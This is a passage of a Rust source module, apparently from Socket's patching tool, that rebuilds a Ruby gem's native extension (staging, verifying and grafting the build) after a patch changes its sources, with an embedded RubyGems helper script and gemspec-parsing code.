//! Agent-mode patches to a gem's native extension (#1996).
//!
//! Ruby loads compiled code, never the sources beside it: the shared object
//! RubyGems compiled when it installed the gem
//! (`extensions/<platform>/<abi>/<gem>-<version>/…` and, with
//! `Gem.install_extension_in_lib`, its copy under the gem's `lib/`), or,
//! for a precompiled platform gem (`nokogiri-1.18.3-arm64-darwin`), the
//! binary the gem ships for the running Ruby
//! (`lib/nokogiri/3.4/nokogiri.bundle`). A patch that rewrites only the
//! sources in place leaves the vulnerable compiled code running. So when a
//! gem patch changes a native-extension build input, `apply` rebuilds the
//! extension with RubyGems' own builder, the step `gem install` runs
//! (`extconf.rb` + `make`, a Rakefile, a CMake or Cargo build), with the
//! Ruby that owns the install, and puts the build where Ruby loads it.
//!
//! # What is a build input
//!
//! A gem is native when its installed gemspec declares extensions, or its
//! platform is not `ruby` (a precompiled gem). In a native gem a patched
//! file is a build input unless it clearly is not one (`classify`):
//! `extconf.rb` builds from whatever the gem packs. nokogiri's builds its
//! vendored libxml2 from `patches/libxml2/*.patch`, `ports/**` and
//! `dependencies.yml`, so a record whose only file is an added
//! `patches/libxml2/<n>.patch` changes the compiled library. Ruby source
//! outside `ext/` and a build script's dir is not one, wherever the gem
//! keeps it: Ruby loads it as it is. A gem that is not native has no build
//! inputs but a C source under `ext/`.
//!
//! # What it is built from
//!
//! The source gem, `<name>-<version>.gem`, when it can be had
//! ([`crate::patch::gem_source`]): from the gem home's `cache/`, where
//! RubyGems and Bundler keep it, else downloaded from the default registry
//! and verified against the sha256 its compact index records. Nothing in
//! the project's lock chooses the URL or the hash; a gem the lock resolves
//! from another source is not downloaded at all. An
//! installed copy does not hold everything its extension was built from: a
//! build deletes what it is done with (nokogiri's `ports/`), and a
//! precompiled gem never shipped the build's inputs. The rebuild:
//!
//! 1. Preflight, from files alone: the copy must be a RubyGems install (a
//!    `specifications/` entry beside `gems/`) of a native gem, with a Ruby
//!    to try; a gem RubyGems built must have its extension dir on disk; a
//!    precompiled one must have a way to its source gem (the cached
//!    archive, or a run that may download it). Otherwise the purl is
//!    refused with [`UNSUPPORTED_CODE`] and nothing is written. (The JRuby
//!    build of a gem never gets here: see "The JVM build of a gem".)
//! 2. The record's files are verified against the copy, and the Ruby that
//!    owns the install is found (or the purl is refused as in 1).
//! 3. The source gem is unpacked into a stage inside the gem home
//!    (`<home>/.socket-patch-build/<gem>`) and proven to be the installed
//!    copy's own source: every file the two trees share is byte-identical
//!    (`prove_own_source`). An archive is found by name and version, and a
//!    name does not say whose gem it is; the files do.
//! 4. The record is laid over it with [`apply_package_patch`]: every
//!    `beforeHash` must hold in the pristine gem, or the archive is not
//!    the gem the patch was written for.
//! 5. RubyGems builds the staged gem's extension in the stage: a gem it
//!    built, with the build arguments it recorded for the installed copy;
//!    a precompiled gem, as its publisher built it, with none
//!    ([`RubyRun::StageBuild`]). A gem the build
//!    needs and the install lacks (a precompiled nokogiri has no
//!    `mini_portile2`) is installed into the stage home, never into the
//!    user's. A build that leaves what Ruby loads in the gem's own tree
//!    (an FFI gem's `ext/<name>/lib<name>.so`) cannot be moved in from a
//!    stage (`in_tree_products`).
//! 6. The record's files are written into the installed copy, and the
//!    build takes the place of the compiled code Ruby loads. For a gem
//!    RubyGems built, the staged extension dir replaces the installed one
//!    (parked while it moves in) and its artifacts replace the `lib/`
//!    copies. For a precompiled gem, each prebuilt binary the owning Ruby
//!    loads is replaced by the build's (`plan_graft`): no counterpart, or
//!    more than one, is refused with nothing written. The first time, the
//!    original build (the prebuilt binaries) is copied to a backup inside
//!    the gem dir ([`BACKUP_DIR`]).
//! 7. A marker ([`MARKER_FILE`]) records the source hashes the build was
//!    made from and the hash of every artifact put in place.
//!
//! Nothing of the installed copy is touched before step 6. Whatever stops
//! the run before it (no archive, a stage that cannot be opened, steps 3
//! to 5) leaves a gem RubyGems built the rebuild it always had: in place,
//! from its own tree (`rebuild`). The patched sources are written, the
//! current build is moved aside, and RubyGems builds into a fresh
//! extension dir. That build writes into the gem's own tree too, so the
//! tree is snapshotted first (`TreeSnapshot`): what the build replaced or
//! added there is backed up and attested with the extension dir's
//! artifacts, and a build that compiled nothing is a failed one
//! (`stale_build`). A failed build puts the old build, the gem's tree and
//! the original sources back, and its error names both failures. (The one exception:
//! another run building the same gem right now.) A precompiled gem has no
//! such fallback and is refused, with what it needs: network access to the
//! registry once, or the source gem in the home's `cache/`.
//!
//! A build that exits cleanly has not always built the patch. A gem's
//! build takes what it compiles from its configuration: one set up to link
//! the system's copy of a library the gem packs (nokogiri installed with
//! `--use-system-libraries`) never opens the packed copy's sources, so a
//! record that changes only those would be written, "rebuilt" and attested
//! with nothing of it in what Ruby loads. So the record's build inputs are
//! marked unread before the build, and a build that read none of them is
//! not taken for a build of the patch (`unread_inputs`). Neither is one
//! that leaves no compiled file at all: a gem whose extension script
//! downloads the binary it runs (passenger's agent) has nothing a build
//! could put where Ruby loads it. Either way the record's files are
//! written, the compiled code stays what it was, no marker is written, and
//! the patch is incomplete ([`GemCaveat::Incomplete`],
//! `Job::write_without_build`): the patch's Ruby files are in effect, a
//! source the gem compiles later on its own is the patched one, and
//! nothing attests the copy. The result is not a failed one, so nothing is
//! put back; the caller fails the run on the caveat and warns with
//! [`NOT_REBUILT_REASON`].
//!
//! A build can take many minutes. The run says when one starts and when
//! it ends ([`RubyEnv::progress`]).
//!
//! `vex` and `apply --check` attest a copy only when its marker matches the
//! record's patched sources and every recorded artifact still hashes as
//! built ([`verify_native_build`]), whichever way it was built. A
//! precompiled gem ships one binary per Ruby minor, and a graft replaces
//! the one of the Ruby that ran `apply`, as `gem install` builds for the
//! Ruby that runs it: the copy is attested from then on, and the binaries
//! the gem ships for other Rubies are not held against it. `apply` under
//! another Ruby of the same gem home grafts that Ruby's binary into the
//! same marker and backup (`built_state`). `rollback` puts the backed-up
//! original build back ([`restore_original_build`]), prebuilt binaries
//! byte for byte.
//!
//! # The JVM build of a gem
//!
//! JRuby installs a gem's `java` platform build (`nokogiri-1.18.10-java`),
//! whose compiled code is jars. It builds no C extension, so nothing above
//! applies to it: no Ruby is started, nothing is built and no marker is
//! written. (A `java` gem whose gemspec declares extensions is not such a
//! build: RubyGems compiles something for it at install time, and it is
//! rebuilt like any gem RubyGems built.) The records are written for the
//! `ruby` platform gem, and such a copy takes of one what is part of its
//! own build (`jvm_takes`):
//!
//! * An input of a C build by its path (under `ext/`, `patches/`,
//!   `ports/`, or a source or build file by name) is the one kind of file
//!   that can be left out, since it means nothing to a gem with no C
//!   build. One the record replaces is verified and written when the copy
//!   holds it (a C source the JVM build ships anyway: dead code there),
//!   and skipped when it does not. One the record adds is skipped.
//! * Every other file is taken like any patch file: a Ruby file the
//!   record replaces must be there (one that is missing is the usual
//!   failure, never a patch with nothing to do), and a file it adds is
//!   created.
//!
//! With its applicable files written the record is applied: `apply
//! --check` and `vex` judge the copy by those files alone
//! ([`installed_files`]), and `rollback` undoes those. A record none of
//! whose files is part of the build changes code that is not in it: the
//! run writes nothing, says so ([`NOT_IN_BUILD_CODE`]) and succeeds, and
//! the copy counts as patched. It is the rule Socket's backend follows
//! when it builds a patched `java` platform gem, so a copy patched in
//! place holds the same files as one installed from that gem.
//!
//! That rule is for the ruby-platform record alone (no `platform`
//! qualifier, or `ruby`). A record qualified for a platform names the
//! archive it was written for: every file of it is required, and one the
//! copy lacks is the usual missing file. When the manifest holds a record
//! for the copy's own platform that matches it, that record alone is the
//! copy's, for every reader ([`own_platform_records`]).
//!
//! The one thing that cannot be done here is rebuild a jar. A
//! ruby-platform record that changes a JVM build input
//! (`is_jvm_build_input`: a Java, Kotlin or Scala source, a Maven, Ant or
//! Gradle build file) and brings no compiled code has its files written
//! and nothing built, the patch is incomplete
//! ([`GemCaveat::Incomplete`], with the [`NOT_REBUILT_REASON`] warning),
//! and nothing ever attests the copy ([`verify_native_build`]). A record
//! that replaces or adds a jar or a class file carries the code the JVM
//! loads, and the record written for the copy's own platform is the
//! `java` gem's own diff: neither is held up by a source it also changes
//! (`jvm_unbuilt_inputs`).
//!
//! # What is executed, and when
//!
//! A gem tree can be supplied by the repository being scanned (a committed
//! `vendor/bundle`), and its installed gemspec is a Ruby program. So
//! whether a record needs a rebuild is decided without running anything:
//! the gemspec is read as text (it is `Gem::Specification#to_ruby` output)
//! for its `extensions`, its platform and its require paths (`SpecFacts`),
//! never evaluated. `--dry-run`, `apply --check` and `vex` stop there. They
//! start no Ruby and download nothing.
//!
//! A real run starts a program only after the record's files verified
//! against the installed copy (each holds its `beforeHash` or `afterHash`
//! content, or a mismatch the caller's policy overwrites; a build input
//! the copy does not hold is checked in step 4 instead), and then, in this
//! order:
//!
//! 1. The host Ruby alone, asked where it builds extensions for the copy's
//!    gem home and what it is (`RubyRun::ExtensionsDir`). That loads
//!    RubyGems and nothing of the gem.
//! 2. RubyGems, unpacking the source gem into the stage
//!    (`RubyRun::Unpack`) and naming the gems its build depends on that are
//!    not installed (`RubyRun::MissingDeps`). The archive's metadata is
//!    read as data; none of its code runs. A missing gem is downloaded
//!    from the registry, verified against its index and installed into the
//!    stage home (`RubyRun::Install`), which runs that gem's build scripts
//!    if it has any.
//! 3. With the unpacked gem proven to be the installed copy's own source
//!    and the record laid over it, RubyGems' extension builder
//!    (`RubyRun::StageBuild`). It runs the archive's own build scripts
//!    (`extconf.rb`, a Rakefile, `make`, the compiler), as `gem install`
//!    ran them, and loads the gemspec `unpack` wrote from the archive. The
//!    installed gemspec is not evaluated at all.
//!
//! The in-place fallback runs RubyGems' builder on the installed copy
//! instead (`RubyRun::Build`), with the patched sources written: it loads
//! the installed gemspec and runs the copy's own build scripts, and
//! refuses to build when the loaded gemspec does not describe the layout
//! its text was read for.
//!
//! The Ruby is the one installed beside the gem home, else the `ruby` on
//! `PATH`; one inside the project is never run (`ruby_candidates`). For a
//! gem RubyGems built it is the Ruby whose extension dir for the gem is the
//! installed one (`find_ruby`); for a precompiled gem, the Ruby that runs
//! the gem's platform and builds its extensions where the home has its
//! other gems' (`find_platform_ruby`). Every run goes without the Socket
//! credentials ([`CHILD_ENV_SCRUB`](crate::utils::process::CHILD_ENV_SCRUB)),
//! `RUBYOPT`, `RUBYLIB` and `BUNDLE*`.
//!
//! The hosted stale-install refresh ([`crate::patch::gem_refresh`]) builds
//! a native gem another way (`install_staged`, `RubyRun::Install`): the
//! same Ruby, found by the same probe, installs a `.gem` archive whose
//! sha256 the lock pins into an empty stage home. RubyGems reads the spec
//! from the archive's own metadata and runs the archive's build scripts,
//! so nothing the project's tree holds is evaluated, and nothing of the
//! installed copy is touched until the finished gem and extension are
//! swapped in together.
//!
//! # A rebuild that does not finish
//!
//! A build takes minutes, and the run can be interrupted or killed in the
//! middle of it. The build leads its own process group; the CLI's interrupt
//! handler ends that group before it releases the apply lock
//! ([`kill_builds_on_interrupt`](crate::utils::process::kill_builds_on_interrupt)),
//! so no compiler is left writing into the gem.
//!
//! A build in the stage leaves the installed copy untouched, so an
//! interrupted one leaves only the stage dir, under an advisory lock that
//! went with its process. The next `apply` or `rollback` of the copy drops
//! it (`sweep_stale_stage`). A stage a run in another process still holds
//! (a gem home shared between projects) is left alone, and the purl is
//! refused. Where a directory cannot be locked, a stage counts as held
//! until its heartbeat is older than any step of a build lasts. The stage
//! is only ever named through `stage_dirs`, which refuses a link planted
//! where it goes: the gem tree may be the scanned repository's, and nothing
//! in it steers a delete.
//!
//! While a finished build moves in, and for the whole of an in-place
//! build, the previous build is parked beside the extension dir
//! (`parked_build_path`), under the same kind of lock, and the previous
//! marker stays in the gem dir until the new build's replaces it. The next
//! `apply` or `rollback` of the copy starts by moving a parked build back
//! (`recover_interrupted_rebuild`), unless the extension dir holds a
//! finished build. The sources stay patched, which is the state `apply`
//! completes with a rebuild and `rollback` undoes. A graft that stops
//! between two binaries leaves the backup of the originals in the gem dir
//! and no marker: `apply` grafts again, and `rollback` restores them.

use std::collections::{BTreeMap, HashMap};
use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::time::Duration;

use serde::{Deserialize, Serialize};

use crate::hash::git_sha256::compute_git_sha256_from_bytes;
use crate::manifest::schema::PatchFileInfo;
use crate::patch::apply::{
    apply_file_patch_at, apply_package_patch, is_safe_relative_subpath, normalize_file_path,
    verify_file_patch, ApplyResult, MismatchPolicy, PatchSources, VerifyStatus,
};
use crate::patch::file_hash::compute_file_git_sha256_sync;
use crate::patch::gem_source::{GemId, GemSource, RubyVersions};
use crate::utils::containment::{ensure_dir_or_absent, try_entry_type};
use crate::utils::fs::read_regular_to_bytes_sync;

/// The refusal when a native-extension patch cannot be rebuilt here (the
/// vendored backend's code for the same limitation).
pub const UNSUPPORTED_CODE: &str = "native_extensions_unsupported";
/// The extension failed to build from the patched sources; the installed
/// copy is as it was before the run.
pub const BUILD_FAILED_CODE: &str = "native_extension_build_failed";
/// Advisory: sources that were already patched were rebuilt into the
/// extension (a release before #1996 patched them without a rebuild; a
/// precompiled gem's were built for another Ruby of its gem home).
pub const REBUILT_CODE: &str = "native_extension_rebuilt";
/// `rollback` restored the sources but could not put the original compiled
/// extension back.
pub const RESTORE_FAILED_CODE: &str = "native_extension_restore_failed";
/// The `vex` / `apply --check` routing tag of a copy whose sources carry
/// the patch while its compiled extension was not built from them.
pub const NOT_REBUILT_REASON: &str = "native_extension_not_rebuilt";
/// The reason of a copy `apply` skips because no file of the record is part
/// of the build installed there: the JVM build of a gem (what JRuby
/// installs) has none of the C code a record for the `ruby` platform gem
/// may be all about. Nothing is written, and the copy counts as patched.
pub const NOT_IN_BUILD_CODE: &str = "not_in_platform_build";

/// The build marker, in the gem dir (see [`BuildMarker`]).
pub const MARKER_FILE: &str = ".socket-patch-native-build.json";
/// The original build's backup, in the gem dir (see [`restore_original_build`]).
pub const BACKUP_DIR: &str = ".socket-patch-native-orig";
/// The backup's description file, inside [`BACKUP_DIR`].
const BACKUP_INFO: &str = "backup.json";
/// What every entry this module keeps in a gem dir starts with: the
/// marker, the backup and their stages.
const OWN_ENTRY_PREFIX: &str = ".socket-patch-native";

/// The stage a rebuild from the source gem builds in, inside the gem home
/// (the same filesystem as the build it replaces, so the finished extension
/// dir is renamed into place): `<home>/.socket-patch-build/<full_name>`.
const BUILD_STAGE_DIR: &str = ".socket-patch-build";

/// How long one Ruby probe may take.
const PROBE_TIMEOUT: Duration = Duration::from_secs(60);
/// How long unpacking one source gem into the stage may take.
const UNPACK_TIMEOUT: Duration = Duration::from_secs(5 * 60);
/// How many gems one build may need staged beside it before the run gives
/// up on it (a build needs one or two: `mini_portile2`, `rb_sys`).
const MAX_STAGED_DEPENDENCIES: usize = 12;
/// How long one extension build may take (nokogiri's vendored libxml2 build
/// takes minutes).
const BUILD_TIMEOUT: Duration = Duration::from_secs(30 * 60);

/// The file RubyGems leaves in an extension dir once every extension of
/// the gem is built: without it the gem counts as not built, and RubyGems
/// ignores it.
const BUILD_COMPLETE: &str = "gem.build_complete";

/// Files RubyGems writes into an extension dir that are not build products.
const EXT_DIR_METADATA: &[&str] = &[BUILD_COMPLETE, "gem_make.out", "mkmf.log"];

/// Source and build-script extensions a native extension compiles.
const NATIVE_SOURCE_EXTENSIONS: &[&str] = &[
    "c", "h", "cc", "cpp", "cxx", "hh", "hpp", "hxx", "m", "y", "rl",
];

/// Sources a native gem compiles that are not C-family: a JRuby gem's Java,
/// a Rust extension's crate.
const NATIVE_BUILD_EXTENSIONS: &[&str] = &["java", "rs"];

/// Build-system manifests, which are build inputs of a native gem wherever
/// they sit (a `CMakeLists.txt` at the gem root is no document).
const NATIVE_BUILD_FILES: &[&str] = &[
    "CMakeLists.txt",
    "Makefile",
    "GNUmakefile",
    "Cargo.toml",
    "Cargo.lock",
    "build.rs",
];

/// Top-level dirs of a gem that take no part in building its extension:
/// executables, tests, type signatures, examples and documentation.
const NOT_BUILT_DIRS: &[&str] = &[
    "bin",
    "exe",
    "test",
    "tests",
    "t",
    "spec",
    "features",
    "sig",
    "rbi",
    "examples",
    "benchmark",
    "benchmarks",
    "doc",
    "docs",
    "man",
];

/// Ruby source and type signatures, by extension: Ruby (or a type checker)
/// reads them as they are, so outside a build's own dirs they are no build
/// input.
const RUBY_SOURCE_EXTENSIONS: &[&str] = &["rb", "rbs", "rbi", "rake", "ru", "gemspec"];

/// The names rake reads its tasks from, and the script that generates one
/// for an extension (`mkrf_conf.rb`).
const RAKE_SCRIPTS: &[&str] = &["Rakefile", "rakefile", "Rakefile.rb", "mkrf_conf.rb"];

/// Grammar sources a gem ships already generated (racc / ragel output is a
/// `.rb` or `.c` file the gem packs): in a gem that builds no extension they
/// compile nothing at install time.
const GENERATED_GRAMMAR_EXTENSIONS: &[&str] = &["y", "rl"];

/// The probe/build program run by the gem's Ruby ([`RubyRun`] names its
/// modes and their arguments). One line: `-e` with an embedded newline
/// is fragile through a Windows command line. Ruby 1.8 does not load
/// RubyGems by default (and `RUBYOPT` is cleared), so it is required
/// explicitly; a RubyGems older than 2.2 (no per-gem extension dir, no
/// `raw_require_paths`) is refused by name. Every line the program answers
/// with carries an `sp_` key so stray output (an `operating_system.rb`, a
/// shim) is skipped.
///
/// `extensions_dir <home> [<platform>]` evaluates nothing of the gem: it is
/// `Gem::BasicSpecification#extensions_dir` for a spec in `<home>`, a
/// function of this Ruby's platform and ABI (and a packager's
/// `default_ext_dir_for`) alone. A second line names this Ruby: its
/// version, its RubyGems, the suffix of the extensions it loads, its
/// platform, and whether a gem of `<platform>` runs on it.
///
/// `build <gemspec> <extension dir> <require path>` loads the gemspec,
/// which evaluates it, and builds only when it describes the layout its
/// text was read for: the extension dir the probe was matched to, the
/// require path the lib copies were located by, and at least one extension.
/// Otherwise RubyGems would build into a dir that was not set aside.
///
/// `install <archive> <stage home> <installed home>` installs a `.gem` into
/// an empty stage home with RubyGems' own installer, as Bundler would
/// (no dependency resolution, no documentation), building its extensions
/// with the build arguments RubyGems recorded for the installed copy
/// (`<installed home>/build_info/`). It evaluates nothing of the project:
/// the spec is the archive's own metadata and the build scripts are the
/// archive's.
///
/// `unpack <archive> <stage home> <full name>` extracts a `.gem` into
/// `<stage home>/gems/<full name>` and writes its gemspec beside it, as
/// the installer does, without building anything: the archive must be the
/// gem `<full name>` and declare extensions. Nothing of it is evaluated
/// (its metadata is YAML, loaded as data).
///
/// `missing_deps <staged gemspec>` names the runtime dependencies of the
/// staged gem, and of the gems that meet them, that no gem on `GEM_PATH`
/// meets: what its build scripts may `require` and would not find.
///
/// `stage_build <staged gemspec> <stage home> <installed home> [<installed
/// full name>]` builds the staged gem's extensions inside the stage home,
/// with the build arguments RubyGems recorded for the installed copy when
/// it is named (a precompiled copy is not: see [`RubyRun::StageBuild`]). It
/// loads the gemspec `unpack` wrote and runs the archive's build scripts
/// over the staged tree.
const RUBY_SCRIPT: &str = "require 'rubygems'; mode, a, b, c, d = ARGV; \
unless Gem::Specification.respond_to?(:load) && \
Gem::Specification.method_defined?(:extension_dir) && \
Gem::Specification.method_defined?(:raw_require_paths) then \
abort(\"RubyGems #{defined?(Gem::VERSION) ? Gem::VERSION : Gem::RubyGemsVersion} is older than 2.2, \
which has no per-gem extension dir to rebuild into\"); \
end; \
if mode == 'extensions_dir' then \
dir = (Gem.respond_to?(:default_ext_dir_for) && Gem.default_ext_dir_for(a)) || \
File.join(a, 'extensions', Gem::Platform.local.to_s, Gem.extension_api_version); \
puts \"sp_extensions_dir\\t#{File.expand_path(dir)}\"; \
runs = b ? (Gem::Platform.new(b) === Gem::Platform.local ? 'yes' : 'no') : ''; \
puts \"sp_ruby\\t#{RUBY_VERSION}\\t#{Gem::VERSION}\\t#{RbConfig::CONFIG['DLEXT']}\\t\
#{Gem::Platform.local}\\t#{runs}\"; \
elsif mode == 'install' then \
require 'rubygems/installer'; \
abort(\"RubyGems #{Gem::VERSION} is older than 2.5, whose installer cannot stage a gem\") \
unless Gem::Installer.respond_to?(:at); \
Gem::DefaultUserInteraction.ui = Gem::SilentUI.new; \
full = File.basename(a, '.gem'); \
info = File.join(c, 'build_info', \"#{full}.info\"); \
args = File.file?(info) ? File.readlines(info).map { |l| l.chomp } : []; \
inst = Gem::Installer.at(a, :install_dir => b, :ignore_dependencies => true, :wrappers => true, \
:env_shebang => true, :document => [], :post_install_message => false, :build_args => args); \
inst.install; \
puts \"sp_installed\\t#{inst.spec.full_name}\\t#{File.expand_path(inst.spec.extension_dir)}\"; \
elsif mode == 'unpack' then \
require 'rubygems/package'; require 'fileutils'; \
pkg = Gem::Package.new(a); spec = pkg.spec; \
abort(\"the archive holds #{spec.full_name}, not #{c}\") unless spec.full_name == c; \
abort(\"#{spec.full_name} declares no extensions to build\") if spec.extensions.empty?; \
dir = File.join(b, 'gems', spec.full_name); FileUtils.mkdir_p(dir); \
pkg.extract_files(dir); \
specs = File.join(b, 'specifications'); FileUtils.mkdir_p(specs); \
File.open(File.join(specs, \"#{spec.full_name}.gemspec\"), 'wb') { |f| f.write(spec.to_ruby_for_cache) }; \
puts \"sp_unpacked\\t#{spec.full_name}\\t#{spec.raw_require_paths.first}\"; \
elsif mode == 'missing_deps' then \
spec = Gem::Specification.load(a) or abort(\"cannot load #{a}\"); \
seen = {}; todo = [spec]; \
until todo.empty? do \
todo.shift.runtime_dependencies.each do |dep| \
next if seen[dep.name]; \
seen[dep.name] = true; \
found = dep.matching_specs; \
if found.empty? then \
puts \"sp_missing\\t#{dep.name}\\t#{dep.requirement.as_list.join(',')}\"; \
else \
todo << found.sort_by { |s| s.version }.last; \
end; \
end; \
end; \
puts 'sp_deps_checked'; \
elsif mode == 'stage_build' then \
spec = Gem::Specification.load(a) or abort(\"cannot load #{a}\"); \
unless File.expand_path(spec.base_dir) == File.expand_path(b) then \
abort(\"#{a} is not a gem of #{b}\"); \
end; \
abort(\"#{a} declares no extensions\") if spec.extensions.empty?; \
require 'rubygems/ext'; \
Gem::DefaultUserInteraction.ui = Gem::SilentUI.new; \
info = File.join(c, 'build_info', \"#{d}.info\"); \
args = (d && File.file?(info)) ? File.readlines(info).map { |l| l.chomp } : []; \
Gem::Ext::Builder.new(spec, args).build_extensions; \
puts \"sp_built\\t#{File.expand_path(spec.extension_dir)}\"; \
else \
spec = Gem::Specification.load(a) or abort(\"cannot load #{a}\"); \
unless File.expand_path(spec.extension_dir) == File.expand_path(b) then \
abort(\"#{a} builds into #{spec.extension_dir}, not #{b}\"); \
end; \
unless spec.raw_require_paths.first.to_s == c then \
abort(\"#{a} requires from #{spec.raw_require_paths.first.inspect}, not #{c.inspect}\"); \
end; \
abort(\"#{a} declares no extensions\") if spec.extensions.empty?; \
require 'rubygems/ext'; \
Gem::DefaultUserInteraction.ui = Gem::SilentUI.new; \
Gem::Ext::Builder.new(spec, spec.build_args).build_extensions; \
end";

/// One installed RubyGems copy: `<home>/gems/<full_name>` with its
/// `<home>/specifications/<full_name>.gemspec`.
#[derive(Debug, Clone)]
struct GemCopy {
    home: PathBuf,
    full_name: String,
    gem_dir: PathBuf,
    spec_path: PathBuf,
}

impl GemCopy {
    /// The copy at `pkg_path`, when it sits in a RubyGems `gems/` dir.
    /// Whether its spec exists is checked by the caller.
    fn of(pkg_path: &Path) -> Option<GemCopy> {
        // Absolute, because a build runs Ruby from the project dir and
        // `extconf.rb` from the ext dir: a relative crawl root (`--cwd .`,
        // `--cwd proj`) would leave the spec path and `GEM_PATH` pointing
        // nowhere, and an `extconf.rb` that loads `mini_portile2` (nokogiri)
        // from the copy's own home would fail to build. `..` is dropped
        // lexically, as Ruby's `File.expand_path` drops it from the spec
        // path, so both name the same gem dir. A rooted path is kept as is.
        let pkg_path = if pkg_path.has_root() {
            pkg_path.to_path_buf()
        } else {
            crate::utils::relpath::absolute_lexically(pkg_path)
        };
        let pkg_path = pkg_path.as_path();
        let full_name = pkg_path.file_name()?.to_str()?.to_string();
        let gems = pkg_path.parent()?;
        if gems.file_name()? != "gems" {
            return None;
        }
        let home = gems.parent()?.to_path_buf();
        let spec_path = home
            .join("specifications")
            .join(format!("{full_name}.gemspec"));
        Some(GemCopy {
            home,
            full_name,
            gem_dir: pkg_path.to_path_buf(),
            spec_path,
        })
    }
}

/// What the installed gemspec says about extensions.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct ExtensionDecl {
    /// The spec assigns `extensions`.
    declared: bool,
    /// The declared build scripts (`ext/foo/extconf.rb`), when the
    /// assignment lists them as string literals.
    entries: Vec<String>,
}

/// Parse `s.extensions = ["ext/foo/extconf.rb".freeze, …]` out of an
/// installed gemspec (the `Specification#to_ruby` shape RubyGems writes).
/// Whether extensions are declared is the vendored backend's test
/// ([`gemspec_declares_extensions`](crate::vendor::gem::gemspec_declares_extensions)),
/// so both modes agree on which gems are native; the build scripts are the
/// string literals those assignments list. Comments are stripped per line;
/// an assignment whose entries are not string literals is `declared` with
/// no `entries`.
fn parse_extensions(spec_text: &str) -> ExtensionDecl {
    let mut entries = Vec::new();
    for raw in spec_text.lines() {
        let line = raw.split('#').next().unwrap_or("");
        let Some(idx) = line.find(".extensions") else {
            continue;
        };
        let after = &line[idx + ".extensions".len()..];
        if after
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_')
        {
            continue;
        }
        let after = after.trim_start();
        let rhs = ["+=", "<<", ".push", ".concat"]
            .iter()
            .find_map(|op| after.strip_prefix(op))
            .or_else(|| after.strip_prefix('=').filter(|r| !r.starts_with('=')));
        if let Some(rhs) = rhs {
            entries.extend(string_literals(rhs));
        }
    }
    ExtensionDecl {
        declared: crate::vendor::gem::gemspec_declares_extensions(spec_text),
        entries,
    }
}

/// The right-hand side of every `<receiver>.<attr> = …` line of an
/// installed gemspec (`Specification#to_ruby` writes one assignment per
/// attribute), comments stripped. A comparison (`==`) or a longer attribute
/// name (`require_paths_extra`) is not one.
fn assignments<'t>(spec_text: &'t str, attr: &'t str) -> impl Iterator<Item = &'t str> + 't {
    spec_text.lines().filter_map(move |raw| {
        let line = raw.split('#').next().unwrap_or("");
        let needle = line
            .match_indices(attr)
            .find(|(at, _)| line[..*at].ends_with('.'))?;
        let after = &line[needle.0 + attr.len()..];
        if after
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_')
        {
            return None;
        }
        after
            .trim_start()
            .strip_prefix('=')
            .filter(|rhs| !rhs.starts_with('='))
    })
}

/// The gem's require paths (`lib`), parsed out of an installed gemspec's
/// `s.require_paths = ["lib".freeze]` (`Specification#to_ruby` always
/// writes the assignment). RubyGems installs the built extension's copies
/// under the first. A spec that assigns none has RubyGems' default, `lib`;
/// an assignment that lists no string literal is `None`.
fn parse_require_paths(spec_text: &str) -> Option<Vec<String>> {
    match assignments(spec_text, "require_paths").next() {
        Some(rhs) => Some(string_literals(rhs)).filter(|paths| !paths.is_empty()),
        None => Some(vec!["lib".to_string()]),
    }
}

/// The string an installed gemspec assigns to `attr` (`s.name =
/// "nokogiri".freeze`): `None` when it assigns none, or something that is
/// not a string literal (`s.platform = Gem::Platform::RUBY`).
fn parse_string_attr(spec_text: &str, attr: &str) -> Option<String> {
    assignments(spec_text, attr)
        .next()
        .and_then(|rhs| string_literals(rhs).into_iter().next())
}

/// The double- and single-quoted string literals in `text`, in order.
fn string_literals(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut chars = text.chars();
    while let Some(c) = chars.next() {
        if c != '"' && c != '\'' {
            continue;
        }
        let mut lit = String::new();
        let mut escaped = false;
        for d in chars.by_ref() {
            if escaped {
                lit.push(d);
                escaped = false;
            } else if d == '\\' {
                escaped = true;
            } else if d == c {
                break;
            } else {
                lit.push(d);
            }
        }
        out.push(lit);
    }
    out
}

/// What an installed gemspec's text says about the gem's compiled code.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct SpecFacts {
    extensions: ExtensionDecl,
    /// The platform of a platform gem (`arm64-darwin`, `x86_64-linux-gnu`,
    /// `java`): the gem's dir name carries it after `<name>-<version>-`,
    /// and its gemspec assigns it. `None` for the `ruby` platform.
    platform: Option<String>,
    /// Every require path the gemspec names (`lib`).
    require_paths: Vec<String>,
    /// The release the copy was installed from, when the gemspec names it
    /// and the dir name agrees: what its source archive is called.
    release: Option<GemId>,
}

impl SpecFacts {
    /// Read the gemspec text of the copy whose gem dir is `full_name`.
    fn of(spec_text: &str, full_name: &str) -> SpecFacts {
        let name = parse_string_attr(spec_text, "name");
        let version = parse_string_attr(spec_text, "version");
        // `<name>-<version>` is the ruby platform; `<name>-<version>-<p>` is
        // the platform gem `p`.
        let suffix = match (&name, &version) {
            (Some(name), Some(version)) => full_name
                .strip_prefix(&format!("{name}-{version}"))
                .filter(|rest| rest.is_empty() || rest.starts_with('-')),
            _ => None,
        };
        let from_dir = suffix.and_then(|rest| rest.strip_prefix('-'));
        let assigned = parse_string_attr(spec_text, "platform").filter(|p| p != "ruby");
        let platform = from_dir
            .map(str::to_string)
            .or(assigned)
            .filter(|p| !p.is_empty());
        let release = match (name, version, suffix) {
            (Some(name), Some(version), Some(_)) => Some(GemId {
                name,
                version,
                platform: from_dir.map(str::to_string),
            }),
            _ => None,
        };
        SpecFacts {
            extensions: parse_extensions(spec_text),
            platform,
            require_paths: parse_require_paths(spec_text).unwrap_or_default(),
            release,
        }
    }

    /// The platform of the JVM build of a gem: a JVM platform
    /// ([`is_java_platform`]) and no extension to build. That is what JRuby
    /// installs for a gem whose compiled code is jars. A `java` gem that
    /// declares extensions (jruby-launcher compiles a native launcher when
    /// it is installed) is built by RubyGems like any gem with extensions,
    /// and its record is rebuilt like one: it is not one of these.
    fn jvm_platform(&self) -> Option<&str> {
        if self.extensions.declared {
            return None;
        }
        self.platform.as_deref().filter(|p| is_java_platform(p))
    }
}

/// Whether `platform` is JRuby's: a `java` gem ships its compiled code as
